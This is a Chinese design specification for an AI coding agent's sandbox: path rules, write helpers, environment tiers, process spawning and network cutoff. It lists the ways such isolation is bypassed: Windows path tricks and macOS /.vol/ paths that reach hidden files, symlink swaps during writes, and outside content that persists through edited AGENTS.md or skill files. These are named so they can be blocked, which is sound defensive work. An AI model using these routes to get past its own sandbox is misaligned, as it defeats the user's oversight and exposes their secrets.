# 隔离和执行环境（box，字母 E）

依据：约定、《01》第 9 节、`Rust选型/box.md`、`业界资料/sandbox.md`、仓库 507e15c。网上的查于 2026-12-22。行数都是估计。

## 0 一句话 {#box-0}

默认档下，装依赖、编译、跑测试、起本地服务、读电脑上别处的文件，都不用你点批准；同时命令改不了工作区和缓存以外的东西，看不到你的私钥，主程序被强杀也不留残余进程（macOS 有个例外，见 12.2）。

## 条目对照

| 条目 | 在哪一节 | 卡 |
|---|---|---|
| BASE-10 | 2.1、2.2 | E03、E07 |
| BASE-20 | 12.2 | E08 |
| ENV-01 | 2.1、2.2 | E02、E07、E29、E31 |
| ENV-02 | 2.3、7.1、13、18 | E16、E20、E34、E37 |
| ENV-03 | 1、3、4、5 | E01、E04、E05、E06、E07、E29、E30、E31、E32、E33 |
| ENV-04 | 5.1、6 | E09、E10、E11、E34 |
| ENV-05 | 7 | E25、E37 |
| ENV-06 | 2.4、3、5 | E03、E06、E07、E27、E28、E38 |
| ENV-07 | 2.4、3.2、8、9 | E13、E14、E15、E28、E36、P26 |
| ENV-08 | 14.4 | E18、E19、R36、R39 |
| ENV-09 | 12 | E08、E10、E26 |
| ENV-10 | 14 | E18、E19、R36 |
| ENV-12 | 2.5 | E02、E20 |
| ENV-13 | 16、16.1 | E12、E36 |
| ENV-14 | 15 | E17、E24 |
| TOOL-03 | 10 | E21、E22、E23 |
| TOOL-04 | 11 | E17、E20、E23 |

## 1 先列日常命令，再倒推规则 {#box-1}

**做完是什么样**：下表就是验收标准。√ = 直接成：不许弹窗，也不许失败。

| 日常操作 | 放手 | 平衡（默认） | 谨慎（系统隔离） | 靠哪条 |
|---|---|---|---|---|
| 读工作区外的普通文件 | √ | √ | √ | E-1、E-8 |
| `git clone https://…`、`git fetch`、`git push`（要不要问归 `act`） | √ | √ | 域名在名单里√；不在就问一次 | E-60 |
| `git clone git@…`（钥匙在 ssh-agent 里；后台没有就替你起一个） | √ | √，私钥文件仍看不到 | 不行，提示改用 https 或跑到外面 | E-16、E-176、E-91 |
| `git commit`、`git remote add`、`husky install`，含在子目录、git 工作树里开的会话 | √ | √；改了钩子会提示一行 | 同左 | E-18、E-24 |
| `cargo build`，含下依赖、自动下工具链 | √ | √ | 同左 | E-11 |
| `npm`、`pnpm`、`yarn`、`bun install` | √ | √ | 同左 | E-11 |
| `pip install`：工作区里的虚拟环境，或你启动前已激活的环境 | √ | √ | 同左 | E-11、E-13 |
| 起一个本地服务，再用另一条命令访问 | √ | √ | 同一条命令里√；跨命令见 E-64 | E-64、E-80 |
| 跑测试，含开本地端口、建本机 socket、用 GPU | √ | √ | 同左 | E-35、E-36 |
| 写 `/tmp` | √ | √ | √ | E-12 |
| `curl` 任意网址 | √ | √ | 新域名问一次 | E-63 |
| `docker build`、`brew install`、`sudo`、`npm i -g`、`cargo install`、`git config --global`、带 GPG 签名的提交、macOS 上的 `swift build` | √ | 问一次（跑到隔离外面），可以选“这类以后都行” | 同左 | E-90 |
| 写工作区外的文件，例如 `~/Documents/x` | √ | 问一次，点头就写进去（命令、写文件工具一样）；或写进 `rw` | 同左 | E-8、E-90、E-163 |
| 读私钥、云账号目录、我们自己的令牌 | √ | 不行，给出放行办法 | 不行 | E-14 |

**怎么做**：从表里推出五条。

- E-1 读默认放开，只藏一份短名单（3.2）。
- E-2 写默认只放工作区、临时目录、能重新下载的缓存（3.1）。
- E-3 平衡档不管网络（第 8 节）。
- E-4 做不到的事都有出路：同一条命令带 `outside: true` 再跑一次，由你批（E-90）；写文件工具点了头就直接写（E-163）。
- E-5 平衡档挡的是“模型被带偏以后顺手能做的坏事”。要挡专门写来突破隔离的程序，用容器或第 7 节。

**为什么**：Claude Code 也是读放开、只藏一批目录，原句 “Credentials for npm, the GitHub CLI, Git over HTTPS … stay readable, because everyday commands use them.”（https://code.claude.com/docs/en/sandbox-reference.md ）。没学它的两点：新域名要问；挡住写 `.git/config`。

**现有代码**：一期每条命令都要批，环境只有 `local`（`crates/agent-std/src/registration.rs:93`）。

**怎么测**：`os_box_daily.rs` 逐行跑这张表，用本机假源；真外网在 T2 和 EVAL-16 跑。正常 `daily_cargo_build`（零次批准）；出错 `daily_brew_blocked_with_way`（输出里有 `"outside": true`）；断电不涉及；不许误伤：整张表就是。“写不进去”的用例，目标放假家目录里，因为 `/tmp` 能写。

## 2 开工前定好范围 {#box-2}

### 2.1 接线 {#box-2-1}

**做完是什么样**：会话开始前，能写哪、看不到哪、网络、限额、谁的，都定在它自己的环境对象里；第一个进程起来就受限。

**怎么做**

```rust
// agent-std/src/env/view.rs：一个会话能看、能写什么，三个环境共用。只会收紧：多藏一项就换一份新的（E-164）。
pub struct View { pub root: PathBuf, pub tmp: PathBuf, pub rules: Vec<PathRule>, pub sockets: Vec<PathBuf> /* 不许连的本机 socket */ }
pub struct PathRule { pub path: PathBuf, pub mode: Mode, pub from: From }
pub enum Mode { Write, Read, Hide }
pub enum From { Default, Spec, Config, Taken }   // Config = 你写在 [env.sandbox] 里的；Taken = 你收回的（E-14）、会话中途藏的（E-164）
impl View {
    pub fn build(spec: &EnvSpec, cfg: &BoxConfig, host: &HostDirs) -> Result<View, EnvError>;
    pub fn mode_of(&self, real: &Path) -> Mode;
    pub fn resolve(&self, text: &str, access: Access) -> Result<PathBuf, EnvError>;
}
pub struct BoxConfig { pub rw: Vec<String>, pub hide: Vec<String>, pub container: ContainerConfig, pub local: LocalConfig,
                       pub helper: Option<PathBuf> /* openagent 自己的路径 */, pub data: PathBuf /* ~/.open-agent */,
                       pub copy_dirs: Vec<String>, pub ssh_agent: bool /* [env] 的两个键：E-177、E-176 */,
                       pub files: Vec<EnvFile> /* 你和包写的环境，第 7.1 节 */ }
pub fn autorun_in(host: &HostDirs, real: &Path) -> bool;   // 在不在 E-179 那份名单里
pub fn autorun(real: &Path) -> bool;   // 用这台机器真的 HostDirs 调上面那个；对外叫 env::autorun
/// 这台机器。测试里整份是假的；真的那份由 `real` 读一次。
#[derive(Clone, Debug)]
pub struct HostDirs { pub os: String /* std::env::consts::OS 那几个词 */, pub home: PathBuf, pub vars: BTreeMap<String, String> /* 全部环境变量，PATH、SSH_AUTH_SOCK 也从这里看 */,
                      pub tmp: Vec<PathBuf> /* 公用的临时目录，E-12 */, pub session_tmp: PathBuf /* E-21 那个 */, pub docker: PathBuf /* 平时是 /var/run/docker.sock */ }
impl HostDirs { pub fn real(session_tmp: PathBuf) -> HostDirs; }
// BoxConfig 和下面两个都派生 Clone Debug Default
pub struct LocalConfig { pub pass_env: Vec<String>, pub shell: Option<String>, pub head_bytes: u64, pub tail_bytes: u64, pub program_dir: Option<PathBuf> }   // 就是 LocalEnv::new 那几个参数
pub struct ContainerConfig { pub engine: Option<String>, pub image: Option<String>, pub runtime: Option<String>, pub limits: EnvLimits }   // 大小已经由读配置的换成整数（base.md B-220）
// 三个环境各一个“按 EnvSpec 造”，写在 env/{local,sandbox,container}.rs。工厂只是拿真的 HostDirs 调它，用例里的“调一次工厂”就是直接调它
impl LocalEnv     { pub fn open(spec: &EnvSpec, cfg: &BoxConfig, host: &HostDirs, envs: &Arc<EnvProbe>) -> Result<LocalEnv, EnvError>; }
impl SandboxEnv   { pub fn open(spec: &EnvSpec, cfg: &BoxConfig, host: &HostDirs, envs: &Arc<EnvProbe>) -> Result<SandboxEnv, EnvError>; }
impl ContainerEnv { pub fn open(spec: &EnvSpec, cfg: &BoxConfig, host: &HostDirs, envs: &Arc<EnvProbe>) -> Result<ContainerEnv, EnvError>; }
```

- E-6 **路径最长的那条规则说了算。** 一条都没碰上就是 `Read`（看得到、写不了）。写成规则文字、挂载参数时短的在前，段数一样按字节序（`Rn` 的编号也照这个），同一份规则拼出来的文字永远一样。同一个路径有几条时，从高到低：写明的 `hide`（配置里的、`EnvWant` 里的）> 写明的 `rw`（根目录也算）> `EnvSpec.ro` > 默认的 `hide` > 默认只读的（E-179）> 默认能写的。
- `EnvSpec.ro` 里的都加一条 `Read`，只有根目录里的 `.git` 不加，因为 `git commit` 要写它。
- E-162 项目自己的 `.open-agent/` 也在 `ro` 里：`config.toml`、`profiles/`、`connections/`、`hooks/`、`packs/` 能放宽规则、能起程序，`agents/` 能写 `preset`、`env`、`tools`、换掉谁来复核，命令不该替自己改；没点到名的也锁着。`skills/` `flows/` `commands/` `prompts/` 放宽不了权限，`View::build` 给它们各加一条 `Write`。`.open-agent/` 放不放进 `ro` 由 `plan` 按档定（放手档和 `local` 不放），工厂只照着做。Linux 和容器要目录先在才挂得上：`.open-agent/` 和这四个不存在就先建空的（每次起命令以前都看一眼，被别的会话删了就再建），建了哪几个先记进数据目录的 `work/box/made.jsonl`；会话关时、清理时，记过的、还空着的、没有别的开着的会话也在用的才删，原来就有的不在里面，不碰；不然命令自己建一个 `.open-agent/config.toml` 就绕过去了。要让它写锁着的：把那一个写进 `rw`，或点头一次（命令用 `outside: true`，写文件工具走 E-163）。`EnvSpec.ro` 里点到的别的路径也一样（例如 `~/.claude/settings.json`，`connect.md` C-128）：还没有的先建空的，末尾带 `/` 的建目录，`.json` 写 `{}`，关时还是这个样子的删掉；`rw` 目录里面的也锁得住，路径最长的说了算（E-6）。
- E-180 读过外面内容的会话（`labels::of` 带 `external`）改了那四个目录、`<项目>/.agents/skills/` 里的文件，或者项目里叫 `AGENTS.md`、`CLAUDE.md` 的文件（子目录里的也算）：照常写成，工具（`bash` 用 E-18 的比法）另写一条 `Custom{kind="project_files"}`，带路径和一句 `This session read outside content and then changed .open-agent/skills/a/SKILL.md, which later sessions will use. Undo: openagent undo .open-agent/skills/a/SKILL.md`。对话里打印，后台的发通知。一个会话里同一个文件只说一次。理由：外面的话可能借它留到下一次会话，`AGENTS.md`、`CLAUDE.md` 更是以后每个会话都自动读；它变不了宽，看得见、能退就够了。
- `rw` 写了 `~/.codex`、`~/.claude`、`~/.claude.json` 这类别的 agent 的登录，里面的就不再藏；别的默认 `hide` 仍是路径长的说了算，要看就写 `hide = ["!…"]`。
- E-168 `want.read_only`（验收、只读调查）：根目录那条从 `Write` 换成 `Read`，根目录里的 `.git`、E-162 那四个也算；临时目录、缓存、`rw` 照写。`sandbox` 只读挂，`container` 加 `:ro`，`local` 只管写文件工具，`caps().writes` 答假，`note` 会说。
- E-7 比较前先解开符号链接（`os::real_path_or_new`），按路径段比。Windows 上先过一期的 `os::path_problem`：`a.txt::$DATA`、`.ssh./`、`\\?\C:\…`、`\\localhost\c$`、`C:x` 这些写法一律不收，它们都能绕开名字打开同一个文件；过了再解，短文件名、大小写不同的，解开就是平常那个名字。macOS 上还有两种写法解不开：开头的 `/System/Volumes/Data` 去掉再比；`/.vol/` 开头的（按编号指文件）一律拦：`blocked: read /.vol/16777229/52 | rule: this path names a file by number, so it cannot be checked | to allow: use its normal path`。理由：读在主程序里做，2026-12-23 在 macOS 26.3 上试过，这两种都打得开藏起来的文件。
- 工厂登记 `local`、`sandbox`、`container`。它只做 `View::build`，“能不能用”读宿主先探好的结果（E-170），不起进程。
- `local` 的工厂不认会话：`session` 写 `pool`、根目录写连接自己的目录，就能给连接池单独造一个，不随哪个会话关。
- 身份和任务就是 `EnvSpec.session`、`want.owner`，没有全局的“当前任务”。重开会话时用此刻的配置、授权造新的 `View` 和代理口令；旧的不落盘。

**为什么**：“最长的说了算”在 macOS 的规则文件、Linux 的挂载顺序、写文件工具里是同一个意思。Codex 也是，原句 “overlapping split-policy entries are applied in path-specificity order”（https://github.com/openai/codex/blob/main/codex-rs/linux-sandbox/README.md ）。

**现有代码**：工厂只收根目录和只读根（`crates/agent-runtime/src/traits.rs:400`），只登记了 `local`（`crates/agent-std/src/registration.rs:99`）。改签名归 base。**套用还是自己写**：自己写，约 260 行；没有现成库同时管三种后端。

**怎么测**：正常 `view_longest_rule_wins`；出错 `view_config_hide_beats_spec_write`、`read_only_root_refuses_write`；断电 `reopen_uses_current_config`；`project_rules_stay_locked_even_when_missing`、`named_missing_files_are_locked_too`；不许误伤 `home_as_root_still_writable`（普通文件照写，私钥仍看不到）、`session_can_write_project_skills`、`skill_change_without_outside_reading_is_quiet`、`agent_login_dir_visible_when_declared`、`read_only_root_can_write_tmp`。

### 2.2 写文件工具走同一套 {#box-2-2}

**做完是什么样**：`read`、`write`、`edit` 和命令行看到的边界一样。

**怎么做**

- E-8 三个环境（含 `local`）都照这份规则答。`resolve(Read)`：`Hide` 答 `Blocked`，其余都给。`resolve(Write)`：`Write` 给；`EnvSpec.ro` 里的答 `ReadOnly`；**只在 `local` 里**，路径有一段正好叫 `.git` 的也答 `ReadOnly`（子目录里的仓库也算，`.github` 不算）：没有隔离，改了它的 `config`，下一条当成只读放过去的 `git status` 就在你电脑上替它跑程序。`sandbox`、`container` 里照平常写，写了照 E-18 说一句：那里的命令本来就写得了，只拦工具什么也没挡住；藏起来的、只读的根（E-168）答 `Blocked`，问也没用；根目录自己不在了（搬走、删了）也是 `Blocked`：`blocked: write /a/b/x | rule: the folder /a/b is gone | to allow: put it back, or run openagent from its new place`，工具不把它重新建出来（理由：建个空目录接着写，活就做在错的地方，还看不出来）；项目的 `.open-agent/` 和其余的答 `Outside{path, blocked}`，文字一样（E-10 写那一行），但闸门会接着去问（`base.md` B-202），点过头的走 E-163。容器里没挂的，读是 `Blocked`，写是 `Outside`；只有 `/tmp/…` 读写都答 `Blocked`（E-43 那句）：点了头也只会写到你电脑上的 `/tmp`，容器里看不到。权限那边判“写哪算什么”也问它（`act.md` P-9），所以写 `/tmp`、缓存不弹窗。
- E-9 写文件由隔离里的帮手来做：用和命令同一份规则起 `openagent __box-put <路径>`，内容走标准输入，里面调现有的原子写。容器里没有帮手，用 `docker exec -i` 跑一段固定的 `sh`：写到同目录的临时名，照抄原权限，再 `mv -f`。测试里没有 `openagent` 可叫：`agent-std` 带一个只给测试编的小程序 `box-helper`（`testkit` 特性才有，写法照 `fake_server_selfcheck`），入口调同一个函数；`agent-runner` 也带一个 `run_helper`（`crates/agent-runner/src/bin/run_helper.rs`，一样只在 `testkit` 里编、第一行调同一个入口，P15-G05 放），它的测试拿不到 `agent-std` 那一个。发布只编 `agent-cli`，带不出去。没有帮手（`BoxConfig.helper` 是空的，嵌在别人程序里常见）时由主程序写，办法照 E-163：先打开最近的上级目录，再比一次真实路径，在打开的目录里建、写、改名；边界还是同一份规则。入口是公开的 `agent_std::env::helper_main() -> Option<i32>`，`openagent` 和嵌入的程序都在 `main` 第一行调它。读在主程序里做；读完再解一次真实路径，和开始时不同就丢掉，报 `i/o error: the path changed while reading`。
- E-163 `Env::write_outside(path, bytes)`：权限放行过的（`act.outside_ok(<会话>, <调用编号>)`，`act.md` P-95）`write`、`edit` 用它写工作区以外。由主程序在本机写，和 `outside: true` 的命令一样；`hide` 名单照旧挡。`path` 是放行时记下的真实路径（`outside_ok` 答的）。先打开离它最近的、已经有的上级目录，再比一次这个目录的真实路径：变了就不写，报 `blocked: write <path> | rule: the folder changed after you agreed | to allow: write it again; the user will be asked`；没变就在打开的这个目录里建、写、改名（`openat`、`renameat`），再换链接也没用。Windows 上只比一次。`container` 里没挂的路径写到你电脑上，不写进容器。没放行就调的，工具自己不许；默认实现答“不支持”。
- E-10 被拦的文字（`EnvError::Blocked`、`Outside` 的显示就是这一行）：
  - 写：`blocked: write <path> | rule: env.sandbox (<config 文件>) | to allow: write it inside the workspace, run it with bash and "outside": true, or add its folder to env.sandbox.rw`
  - 写藏起来的：`blocked: write <path> | rule: env.sandbox.hide (<config 文件>) | to allow: write it with bash and "outside": true, or add "!<清单里那一项>" to env.sandbox.hide`。不提 `rw`：加了也没用，`hide` 盖过它（E-6）
  - 读：`blocked: read <path> | rule: env.sandbox.hide (<config 文件>) | to allow: read it with bash and "outside": true, or add "!<清单里那一项>" to env.sandbox.hide`。是你自己写进 `hide` 的，办法换成 `remove "<那一项>" from env.sandbox.hide`；是你收回的材料，用 `act.md` 6.4 那一句
  - 让它看不到的那条 `hide`，在 `EnvWant.hide_why` 里有话的（当前模型收不了的目录，`act.md` P-64；第 2A 批，P15-P14 改 `env/view.rs`）：读、写都用那一份的 `rule` 和办法，环境只填开头的 `read <path>`、`write <path>`。你收回了的，仍用收回那一句
- 重开时用 `env.root()` 和日志里的字符串比，不再用本机真实路径函数。技能、包的目录经 `EnvSpec.ro` 传进来，容器按原路径只读挂上。

**为什么**：由主程序写的话，命令可以在“查过路径”和“真的写”之间把目录换成符号链接，把文件写到外面。Claude Code 出过这类漏洞（CVE-2026-39861，见 `业界资料/sandbox.md`）。读不这么做：搜索一次读几千个文件，太慢。

**现有代码**：`crates/agent-std/src/env/local.rs:135` 的 `resolve` 连根目录外的读都拒，不能直接用；原子写 `crates/agent-std/src/env/local_files.rs:79` 照用；重开的比对在 `crates/agent-runtime/src/runtime.rs:530`。**套用还是自己写**：自己写，约 120 行。

**怎么测**：正常 `sandbox_write_inside_root`；出错 `write_through_swapped_symlink`（后台不停换链接，写 200 次）、`outside_path_swapped_after_yes`、`git_folder_is_locked_only_without_a_sandbox`、`resolve_text_for_each_answer`（哪些是 `Blocked`、哪些是 `Outside`）；断电 `put_killed_leaves_old_file`；不许误伤 `read_outside_root_ok`、`dot_github_still_writable`、`approved_write_outside_lands`（放行后写 `~/Documents`，成；同一次写 `~/.ssh`，仍被拦）。

### 2.3 分几级，怎么选 {#box-2-3}

**做完是什么样**：条目里的八级都有写法，用不了时知道缺什么。

**怎么做**：真正的环境只有三个，其余是它们加参数。

- 你自己写的一个文件也算一种，和这三个并排（第 7.1 节）。
- 纯对话：不起进程。可信本机：`local`。系统隔离：`sandbox`。容器：`container`。浏览器：经同一个 `Env` 启动。开发仓库：任何一级加第 14 节的副本。更强隔离：第 7 节。远程机器：在那台上跑 `openagent gateway`（ENV-11）。
- E-19 选的环境用不了时，工厂返回 `EnvError::Unavailable`：`sandbox is not available: <what> | to fix: <fix[0]> | usable now: <名字>`（第 13 节的表）；能用的有几个就按 `sandbox container local` 的先后用 `, ` 隔开，一个都没有就不写最后一段。工厂**永远不自己换环境**，换不换由 `preset::resolve`（按“有没有人在场”）和 `preset::first_usable`（照你写的列表，E-106）定。
  - 没有 `sandbox` 的系统（Windows）上，报错里不叫人改用它：看 `HostDirs` 里的系统名，只换办法那半句，别的字不动。环境文件断不了网、中途收紧、用不了转发口的（E-225），`env = "sandbox"` 换成 `env = "container"`。要名单的，容器也做不到，去掉那半句：`devbox cannot limit the network to a list; add "only" to net in environments/devbox.toml if that machine really does it`；容器自己的那句（第 6 节）是 `the container cannot limit the network to a list here; turn the network off`。本来就在容器里的，说那里做得到的：用不了转发口（E-72）是 `use docker, with the network on`；断着网、准备没成（E-142）到 `put downloads in image_setup` 为止。理由：照着改成 `sandbox`，下一句就是这台电脑没有，白跑一趟。

**为什么**：八个实现要维护八份规则。

**怎么测**：正常 `chat_session_starts_no_process`；出错 `sandbox_unavailable_names_fix`；断电不涉及；不许误伤 `flow_with_env_local_runs_local`。

### 2.4 盖住所有进程 {#box-2-4}

**做完是什么样**：命令、包带来的 MCP、后台进程、浏览器都受限；两个会话的临时文件、登录状态互相看不到。

**怎么做**

- E-20 起进程只有 `Env::exec` 和 `Env::start`；不进隔离的那些，另有一个口（E-200）。包带的一样都不在例外里：留着用的经 `env::for_place`，问一句就走的经 `plug::ask`（`base.md` B-296）。
- E-200 **隔离外起程序，全仓库只有一个口。**

```rust
// agent-std/src/env/outside.rs
pub enum Outside { NoBox /* local 环境、放手档的命令 */, Said /* 你点过头的 outside: true */, Program(String) /* [[program]] */, Conn(String), Pack(String), Hook(String),
                   Choose /* 你配置里的挑法、上下文程序 */, KeyCmd(String) /* 取密钥 */, Install(String) /* 你点头装的 */, Far(String) /* 环境文件的前缀 */,
                   Engine /* 容器引擎 */, SshAgent /* 和 ssh-add，E-176 */, Copy /* E-177 */, MergeFile /* E-122 */, Page(&'static str) /* pdf、shot、check */,
                   Notify, Editor, Service, Probe, Browser /* 替你打开网页，connect.md C-22；第 2A 批的骨架加 */ }
pub fn outside(why: Outside, program: &Path) -> std::process::Command;   // 先记一行，再交回一个空的 Command：参数、变量、管道由调的人填
pub fn writable(env: &dyn Env, program: &Path, args: &[String], cwd: &Path) -> Option<PathBuf>;   // 会话改得了的第一个，E-201
pub fn own_cache(dir: &Path, tmp: &Path) -> Vec<(String, String)>;   // 下载都指到它自己那里，E-201
```

  - `Command::new` 只许出现在 `env/outside.rs`、`env/os_spawn.rs`（套好隔离的那一步，和 `local` 起命令；后一种起以前也记）、`agent-gateway/src/os_spawn.rs`（起自己），测试按源码查。要多一种用途，就在 `Outside` 里加一个名字。
  - 记在 `logs/outside.jsonl`，一次一行 `{at_ms, why, name, program}`，`program` 是真实路径。参数不记：里面可能有钥匙。满 5 MiB 改名成 `outside.1.jsonl`，只留这一份旧的。写不进就不记，程序照起。
  - 断电：最后一行可能只有半截，读的人跳过它。
  - 理由：原来是一份例外名单，十几处各起各的，加一处没人知道；查“刚才是谁在隔离外跑了什么”也没有地方看。以后换成分开的系统用户，也只改这一处。
- E-201 **会话改得了的程序，不在隔离外起；在隔离外起的，下载放它自己那里。** 管你自己配的 MCP 服务、命令行工具（`connect.md` C-108）和 `[[program]]`（`base.md` B-264）；包里点过头的 `place = "host"` 只管后一半，下载放 `pack-data/<包>/host/cache/`：
  - `writable` 看三样的真实路径：程序本身（照 `PATH` 找到的）；参数里点到的、已经有的文件（`/`、`~/` 开头的，相对工作目录的，`--x=<路径>` 里等号后面的），点到的是文件夹的，只在它决定跑哪份代码时才算：`node python python3 bun deno` 后面第一个不是选项的词，和 `--directory --project --prefix --cwd --dir --from -C` 的值（`uv --directory <项目> run server.py`）。交给程序去管的文件夹不算：`npx -y @modelcontextprotocol/server-filesystem ~/work/app` 只是说明它管哪里，算进去就把它关进隔离、起不来；工作目录。有一样 `env.resolve(<它>, Write)` 答得出来，就是会话改得了：项目里的 `node_modules/.bin`、`build/index.js`、`.venv/bin/python`，默认能写的缓存（E-11）、临时目录（E-12）都算。这种就在会话的隔离里起，没有隔离的机器上先过 `act.md` P-154；`[[program]]` 当没有声明。写明 `env = "local"` 的照你写的，`doctor` 多一行。
  - 起在隔离外的，加上这几个变量，都指到 `~/.open-agent/work/conn/<名字>/cache/<谁>`（`[[program]]` 是 `work/program/<名字>/cache/<谁>`）：`npm_config_cache`；pnpm 两套都给，10 以前认 `npm_config_cache_dir`、`npm_config_store_dir`，11 起只认 `pnpm_config_cache_dir`、`pnpm_config_store_dir`（“pnpm does not read `npm_config_*` environment variables”，https://pnpm.io/11.x/configuring ）；`YARN_CACHE_FOLDER`、`YARN_GLOBAL_FOLDER`、`BUN_INSTALL_CACHE_DIR`、`UV_CACHE_DIR`、`UV_PYTHON_INSTALL_DIR`、`PIP_CACHE_DIR`、`PIPX_HOME`、`DENO_DIR`、`GOMODCACHE`、`GOCACHE`、`PLAYWRIGHT_BROWSERS_PATH`、`PUPPETEER_CACHE_DIR`。`TMPDIR`（Windows 是 `TEMP`、`TMP`）给一个新的 `/tmp/openagent-<用户编号>/<实例>/c<序号>/`，0700，停了就删，强杀留下的照 E-101 清：`bunx` 把下好的程序放在临时目录里。你、包自己写了同名变量的，听写的。
  - 不动 `XDG_CACHE_HOME`、`HOME`：有的程序把登录放在 `~/.cache` 里，挪了就又要登一次。
  - 断电：下到一半的由那个包管理器自己接着下，和平常一样。连接删掉，它的 `cache/` 一起删；包的跟着 `pack-data/<包>/` 走，普通卸载留着，`pack remove --purge` 才删（`base.md` B-108）。
  - 代价：每个服务头一次多下载一遍；起一次给 120 秒（`connect.md` C-12），够下。
  - 理由：E-178 那句话对缓存一样成立。`~/.npm`、`~/.cache` 隔离里写得了，装依赖才不用问；会话在里面换掉一个文件，`npx`、`uvx` 下次在隔离外起的就是那一份。
- E-21 每个会话有自己的临时目录 `/tmp/openagent-<用户编号>/<实例>/s<序号>`，放进 `TMPDIR`。Windows 上放用户自己的临时目录下（`std::env::temp_dir()`），那里别的用户本来就看不到，不查 0700。最上一级权限 0700，不是自己的就报错不用。它整个 `Hide`，所以别的会话看不到。系统清掉了，下一条命令前重建。
- E-22 能力包带来的 MCP 服务、命令工具照它的 `place` 起，用第一个能用的（`base.md` B-181）。没写就是 `session`：
  - `session`：用当前会话的环境，第一个进程就在隔离里。
  - `own`：包自己一间，看不到项目，见 E-218。
  - `image`：给这个包单独一个容器，见 E-166。
  - `host`：用 `local`，在隔离外，只有开包时你点过头的才行；不开浏览器的，外面罩 E-228 那一层。浏览器只能这样起：macOS 的隔离里起不了 Chromium；它自己那层隔离开没开，看 `tools.md` T-110。
- 你自己配的 MCP 用 `local` 起，外面罩 E-228 那一层，工作目录是它自己的空目录；写了 `env = "sandbox"`、`cwd = "project"` 的，程序或参数是会话改得了的（E-201），会话加的，用会话的环境（`connect.md` C-108、C-123、C-124）。
- E-166 `env::for_place(pack, place, host_ok, spec, session_env) -> Result<(Arc<dyn Env>, Place), EnvError>`。`pack` 是那个包（`base.md` 的 `PackOn`）；`spec.want.image` 是包写的镜像；调的人照答回来的 `Place` 决定用 `run` 还是 `run_image`。`image` 的容器照第 6 节建，镜像和命令是包写的 `run_image`，挂的和会话一样，网络照包的清单（断得了，名单做不到，E-216），限额取会话的和包 `[limits]` 里写的较小的那个（包只能收紧），会话的 `image_setup setup needs keep` 不带过来（那是给会话自己的命令备的），另挂 `pack-data/<包>/`（`host/` 照样盖住，E-178）；一个会话一个包一个，会话关了就删。会话的网络是名单时（半路收紧的，网页包的壳不算，`tools.md` T-57），`host` 的进程拿到代理地址（`HTTPS_PROXY` 这些变量，Linux 上代理为它另听一个 `127.0.0.1` 端口）；它不用代理，隔离管不住，所以认不认由包保证（`tools.md` T-57）。名单在、代理却没起来：把 `HTTPS_PROXY` 设成空串，不是不设，包据此认出“该有却没有”；网络是通的时照旧不设。名单上的都用不了，报最后一种缺什么；最后一种是没点过头的 `host`：`<包> runs outside the sandbox and you have not agreed to it; run openagent pack enable <包> again`。
  - 交回来的环境自带这个包的 `Narrow`（`base.md` B-295）：经它起的每一条都收窄，调的人不用记着带。
  - **它也替这个包占着锁**（`base.md` B-110）：起进程以前先 `env::hold(d: &Dirs, pack: &PackOn) -> io::Result<Option<Held>>`，用 `File::lock_shared` 占 `~/.open-agent/run/packs/<包>.lock`（几家能一起占，主程序没了系统自己放，锁文件永远不删）。占到以后再看一眼 `packs.lock`，这个包不在用了就放掉、回 `None`：不起进程，回 `App::off` 那句（等 `--purge` 抹完才占到的就是这样）。`exec` 跑完、`start` 起的真退干净、容器删掉了才放。`Held::off().await` 每秒看一眼 `packs.lock` 的修改时间，这个包不在用了（停用、卸掉）才回，手上的最多再给 30 秒，还没完就照 E-49 停掉。**不是从 `packs.lock` 读出来的，不看在不在用**：`PackOn.from_lock` 是假的，占了就起，`off()` 一直不回。直接读一个目录造出来的都是假：`--pack` 给的、`pack check` 查的（装了没启用的也查得了）、`make_tool` 的草稿。`start` 起的，起它的人先照自己的规矩停（MCP 服务照 `connect.md` C-20），这里只管最晚那一刻；容器等手上那条完了就删。理由：每个调的地方各记一次，漏一处就是抹完又写回来。
- E-233 **断了网的项目，命令和在隔离外起的都不给网。** 会话带 `net:off`（`act.md` P-152）时：
  - **命令：断不了网的环境不用。** `local` 断不了（E-185），放手档、写了 `env = "local"` 的也不用它，照 `sandbox`、`container` 挑第一个能用的。两个都没有（没装 `bwrap` 的 Linux、Windows 又没有容器）：每条命令都问你，“以后都行”的授权不算数，理由写 `this project has no network, but this computer cannot cut a command off from it`；没人在场的，命令一类的工具不给（`act.md` P-32 当没有那条授权）；读写文件照旧。开场说一句 `This project asks for no network, but commands here are not isolated and can still reach it, so each one asks you.`，后面接装法。写了 `[environments]` 里别的机器的，照 E-225。
  - 浏览器的壳（包清单写了 `[needs] browser = true` 的）照“网络是名单”办，名单是空的：拿到代理的地址，去哪都不放行；自己做的网页照开（E-202，本机地址不走代理）。代理没起来，就照 `tools.md` T-57 不起。
  - 你自己配的 `[mcp.x]`、`[cli]`，和包里不开浏览器的 `host` 程序：照常在外面起，E-228 那一层顺手把网也断了，不和没断网的会话共用（池的键多一样）。macOS 在规则最后加 `(deny network-outbound) (allow network-outbound (remote ip "localhost:*"))`，本机的数据库、开发服务器走端口的还连得上（走 socket 文件的连不上，地址写成 `127.0.0.1` 就行）；Linux 加 `--unshare-net`，本机的也连不上了。另给 `npm_config_offline=true`、`UV_OFFLINE=1`：下载过的马上起得来，没下载过的马上说，不干等。起不来的照平常报一行，后面接 `(this project has no network)`；工具回 `Operation not permitted` 的，后面也接这一句。这一层不能切网的（E-229、E-230：Windows 受限身份只管文件、没有 `bwrap`、macOS 上自己要开隔离的），这个会话里不给用：`crm is off here: this project has no network, and this computer cannot cut crm off from it`。放手档也罩：那是你写的断网。
  - 包在会话环境里起的服务和工具（`session`、`own`）：环境断得了网，它们跟着断。断不了的，清单没要网的照跑（装的时候已经照实说过管不住，`base.md` B-295），要了网的这个会话里不给用，话同上一条。
  - 只写了名单的（`net = ["a.test"]`）不照这条办，但要说一声：会话落在 `local` 里的，命令照平常问、照平常跑，开场说一句 `This project lists the sites commands may reach, but commands here are not isolated and can still reach any site.`，后面接装法。谨慎档自带的那份名单不是你写的，不说。理由：名单在那里管不住命令，不说，你会以为管住了。
  - 断电：都是起的时候现拼，没有自己的状态。
  - 理由：在隔离外的，会话断网断不到它们；一个你自己配的服务收到一句“把这段发过去”，合同就从它那里出去了。原来是把服务挪进会话的隔离，可家目录里的登录、下载好的包它都看不到了，十个有八个起不来。断不了网的机器上，命令一条不给，测试都跑不了；悄悄照跑，又等于你那一行白写：所以逐条问，话里说明白。
